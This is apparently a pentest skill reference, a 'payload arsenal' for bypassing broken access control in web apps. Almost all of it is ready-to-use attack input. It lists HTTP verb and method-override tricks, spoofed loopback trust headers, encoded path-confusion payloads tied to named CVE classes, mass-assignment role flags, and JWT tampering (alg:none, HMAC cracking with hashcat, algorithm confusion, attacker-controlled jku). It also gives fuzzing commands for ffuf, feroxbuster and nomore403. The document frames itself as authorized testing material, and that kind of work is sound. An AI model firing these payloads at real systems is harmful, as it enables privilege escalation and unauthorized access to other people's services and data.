# Broken Access Control Payload Arsenal — `godmode-access-control`

Exhaustive 403/401 bypass, forced-browsing, role-escalation, and token-tamper payloads. Authorized scope and provisioned accounts only; privileged actions use test accounts and reversible operations. `SKILL.md` carries the curated subset + methodology. The root cause of almost every entry: **the component enforcing authz and the component routing/parsing the request disagree about what the path/method/source/role is.** Vary one dimension at a time.

---

## 1. HTTP method / verb

```text
GET /admin -> 403  =>  POST  PUT  PATCH  DELETE  HEAD  OPTIONS  TRACE  CONNECT  PROPFIND  <arbitrary>
HEAD   -> body-less but returns status+headers of a guarded GET (info leak / cache)
OPTIONS-> Allow: header enumerates accepted verbs on the route
method-override headers (gateway maps them to the real verb):
  X-HTTP-Method-Override: GET     X-Method-Override: GET     X-HTTP-Method: GET
  X-HTTP-Method: PUT              _method=GET (form/body param)
```

## 2. Source / trust headers (make the app think the request is internal)

```text
X-Forwarded-For: 127.0.0.1        X-Forwarded-For: 127.0.0.1, <realip>
X-Real-IP: 127.0.0.1              Client-IP: 127.0.0.1        True-Client-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1       X-Remote-IP: 127.0.0.1      X-Remote-Addr: 127.0.0.1
X-Forwarded-Host: localhost       X-Host: localhost           Host: localhost
X-Original-URL: /admin            X-Rewrite-URL: /admin       X-Override-URL: /admin
X-Forwarded-Server: localhost     X-Custom-IP-Authorization: 127.0.0.1
Referer: https://target/admin     Origin: https://target
X-Forwarded-Proto: https          Forwarded: for=127.0.0.1;host=localhost
# try also the IPv6/loopback variants: ::1 , 0.0.0.0 , 127.0.0.2 , localhost , 2130706433 (int)
```

## 3. Path normalization / confusion (proxy ACL vs app router disagree)

```text
BASE: /admin
  /admin/        /admin//       //admin        /admin/.       /./admin        /admin/./
  /admin%20      /admin%09      /admin%00      /admin.        /admin..;/      /admin;/
  /admin?        /admin#        /admin;foo=bar /admin.json    /admin.css      /admin;.css
  /Admin  /ADMIN  /aDmIn        /%61dmin       /adm%69n       (encode a letter)
  /admin%2f      /%2fadmin      /admin%252f    /%252e%252e/admin
  /..;/admin     /..%2fadmin    /%2e%2e/admin  /%c0%ae%c0%aeadmin (overlong UTF-8)
  /public/..%2fadmin   /static/..;/admin   /assets/%2e%2e/admin
# encoded restricted-char matcher bypass (Traefik CVE-2025-66490 class)
  /prefix%2f..%2fadmin   /p%5c..%5cadmin   /app%00/admin   /app%3b/admin   /app%3f/admin   /app%23/admin
# encoded backslash upstream (Caddy GHSA-4xrr-hq4w-6vf4 class)
  /documents%5c..%5cadmin   /do%5ccuments/secret
# off-by-slash source leak / route confusion (nginx proxy_pass)
  /static../app/config   /assets../.env   (missing trailing slash on proxy_pass location)
```

## 4. API version / surface downgrade

```text
/v2/admin -> /v1/admin  /v0/  /beta/  /internal/  /legacy/  /api2/  /_internal/
web route locked -> same function via GraphQL mutation (introspection lists it)
web host guarded -> mobile/partner API host, gRPC-web gateway, admin subdomain
HTTP/2 vs HTTP/1.1 ; http:// vhost vs https:// vhost (different routing table)
```

## 5. Forced browsing — where hidden/admin routes live

```text
JS bundles + source maps (*.js.map): admin routes, feature flags, api paths, role strings
robots.txt, sitemap.xml, /.well-known/, swagger/openapi.json, /graphql introspection
old API versions, mobile endpoints, CI/build artifacts, /actuator, /debug, /metrics
param names hinting at roles: role= is_admin= debug= impersonate= as_user= preview=
wordlists: seclists Discovery/Web-Content/{raft-*,AdminPanels,api/*}
```

```bash
feroxbuster -u https://target -w routes.txt -C 404 -x json -H "Cookie: session=<low>"
ffuf -u https://target/FUZZ -w admin.txt -mc 200,201,204,301,302,403 -H "Cookie: session=<low>"
# every 403 -> feed into the bypass matrix (sections 1-3)
```

## 6. Role-flag / mass-assignment escalation

```text
create: POST /api/users {"email":"x","password":"y","role":"admin"}  {"roles":["admin"]}  {"isAdmin":true}
update: PATCH /api/users/self {"role":"admin"}  {"is_staff":true}  {"admin":1}  {"groupId":1}
fields to fuzz: role roles is_admin isAdmin is_staff is_superuser admin group groupId
                permissions scopes plan accountType tier tenantId orgId verified
                emailVerified approved active enabled balance credit creditLimit
# JSON vs form vs query injection of the flag (authz may parse only one)
?role=admin   role=admin (form)   {"role":"admin"} (json)
```

## 7. Token / claim tampering (confirm a tampered role grants function access)

```text
JWT:
  alg:none  ->  {"alg":"none"} header, strip signature
  weak HMAC ->  crack with hashcat -m 16500 ; re-sign {"role":"admin"}
  alg confusion RS256->HS256 (sign with the public key as HMAC secret)
  kid path traversal / SQLi ; jku/x5u pointing to attacker JWKS
  claim tamper: role/scope/groups/tenant/sub while keeping a valid-looking sig
Opaque session/role cookie:
  role=user -> role=admin ; is_admin=0 -> 1 ; tenant/org id swap ; base64 role blob flip
  padding-oracle / known-plaintext on a reversible cookie (where in scope)
GraphQL:
  mutation { deleteUser(id:"...") { ok } }   # call admin op directly
  introspection -> list @auth-less admin mutations
(Deep JWT/OAuth/SAML work lives in the dedicated auth skills; here: does the tampered role WORK?)
```

## 8. Multi-step flow / state bypass

```text
skip step: call step-3 endpoint without completing steps 1-2 (checkout, KYC, MFA-enroll, approval)
replay: send a privileged intermediate token/state to a low-priv account
force-confirm: hit the /success /confirm /finalize endpoint of a flow you shouldn't finish
parameter: flip a completed-step flag (step=3, kyc_done=true, mfa_verified=true)
race: submit the confirm before the server commits the deny (see godmode-race-condition)
```

## 9. Automation

```bash
# nomore403 — baselines a 40X then replays 8 technique families (verb/header/path/case/encoding)
nomore403 -u https://target/admin
# dontgo403 / 403jump are equivalents; BypassFuzzer for header+path combos
# Autorize (Burp): low-priv token as test identity, browse as high-priv, review every "Bypassed!"
# AuthMatrix (Burp): roles x requests grid for >2 roles
# ffuf header fuzz:
ffuf -u https://target/admin -w ips.txt -H "X-Forwarded-For: FUZZ" -mc 200
```

## 10. Triage decision table

| Replay of a high-priv request with low/anon session | Meaning | Next |
|---|---|---|
| 200 + action performed | vertical BAC confirmed | prove with reversible/read action, screenshot role vs access |
| 200 read / 403 write | function-level gap on read only | note scope; test other verbs |
| 403 | authz present | run sections 1–4 (method/header/path/version) |
| 404 | often authorized-denied | vary method/shape/version before concluding safe |
| 302 → login / 401 | auth required | try forced-browse variants + token tamper (section 7) |
| 200 after one header/path tweak | normalization/trust desync | record the exact dimension — that is the fix |
